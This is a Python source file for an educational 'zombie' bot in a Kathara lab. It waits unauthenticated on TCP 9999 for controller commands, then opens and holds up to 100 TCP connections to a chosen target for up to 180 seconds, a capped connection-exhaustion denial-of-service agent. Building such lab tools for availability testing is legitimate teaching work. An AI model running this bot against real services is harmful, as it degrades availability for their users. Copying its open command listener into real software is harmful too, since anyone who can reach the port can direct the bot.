#!/usr/bin/env python3
"""
zombie.py - educational agent for a Kathara lab.
It receives an ATTACK command from the controller and opens controlled TCP
connections to the target service. The load is deliberately bounded and timed
for availability tests in a closed environment.

Commands on TCP 9999, one per connection:
  ATTACK <ip> <port> [connections] [duration]  replaces any running load
  STOP                                         ends the running load
  PING                                         readiness probe, answers PONG
"""
import socket
import sys
import threading
import time

LISTEN_HOST = "0.0.0.0"
LISTEN_PORT = 9999
MAX_CONNECTIONS = 100
MAX_DURATION = 180
DEFAULT_CONNECTIONS = 30
DEFAULT_DURATION = 60
CONNECTION_CYCLE = 8


def open_and_hold(target_ip: str, target_port: int, hold_seconds: int, stop: threading.Event) -> None:
    """Maintains pressure for the full duration by reconnecting before the server timeout."""
    deadline = time.monotonic() + hold_seconds
    while time.monotonic() < deadline and not stop.is_set():
        try:
            with socket.create_connection((target_ip, target_port), timeout=3):
                cycle_end = min(deadline, time.monotonic() + CONNECTION_CYCLE)
                while time.monotonic() < cycle_end and not stop.is_set():
                    stop.wait(min(0.5, cycle_end - time.monotonic()))
        except Exception:
            stop.wait(0.1)


# The load in progress: STOP or a new ATTACK sets its event.
current_stop = threading.Event()
load_lock = threading.Lock()


def stop_load() -> None:
    with load_lock:
        current_stop.set()


def run_load(target_ip: str, target_port: int, connections: int, duration: int) -> None:
    global current_stop
    connections = max(1, min(connections, MAX_CONNECTIONS))
    duration = max(1, min(duration, MAX_DURATION))
    with load_lock:
        current_stop.set()  # one load at a time: never more than MAX_CONNECTIONS
        stop = current_stop = threading.Event()
    print(f"[Zombie] Controlled load against {target_ip}:{target_port}: {connections} connections for {duration}s", flush=True)

    threads = []
    for index in range(connections):
        if stop.is_set():
            break
        t = threading.Thread(
            target=open_and_hold,
            args=(target_ip, target_port, duration, stop),
            name=f"zombie-worker-{index}",
            daemon=True,
        )
        t.start()
        threads.append(t)
        time.sleep(0.02)

    # Keep the listener responsive while recording completion in the background.
    def joiner():
        for t in threads:
            t.join()
        print("[Zombie] Load " + ("stopped" if stop.is_set() else "complete"), flush=True)

    threading.Thread(target=joiner, daemon=True).start()


def parse_command(data: str):
    parts = data.strip().split()
    if len(parts) < 3 or parts[0].upper() != "ATTACK":
        raise ValueError("invalid command. Format: ATTACK <ip> <port> [connections] [duration]")
    target_ip = parts[1]
    target_port = int(parts[2])
    connections = int(parts[3]) if len(parts) >= 4 else DEFAULT_CONNECTIONS
    duration = int(parts[4]) if len(parts) >= 5 else DEFAULT_DURATION
    return target_ip, target_port, connections, duration


def handle_command(data: str) -> str:
    """The reply to one command; an ATTACK returns once its workers are started."""
    word = data.strip().split()[0].upper() if data.strip() else ""
    if word == "PING":
        return "PONG\n"
    if word == "STOP":
        stop_load()
        print("[Zombie] Load stop requested", flush=True)
        return "OK stop\n"
    try:
        target_ip, target_port, connections, duration = parse_command(data)
    except ValueError as exc:
        return f"ERROR {exc}\n"
    run_load(target_ip, target_port, connections, duration)
    return "STARTED\n"


def main() -> int:
    server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server_socket.bind((LISTEN_HOST, LISTEN_PORT))
    server_socket.listen(5)
    print(f"[Zombie] Listening on {LISTEN_HOST}:{LISTEN_PORT}", flush=True)

    while True:
        conn, addr = server_socket.accept()
        with conn:
            try:
                conn.settimeout(5)  # a silent client must not block the listener
                reply = handle_command(conn.recv(1024).decode(errors="ignore"))
                conn.sendall(reply.encode())
                if reply.startswith("ERROR"):
                    print(f"[Zombie] Command rejected from {addr}: {reply.strip()}", flush=True)
            except OSError as exc:
                print(f"[Zombie] Connection from {addr} failed: {exc}", flush=True)


if __name__ == "__main__":
    sys.exit(main())
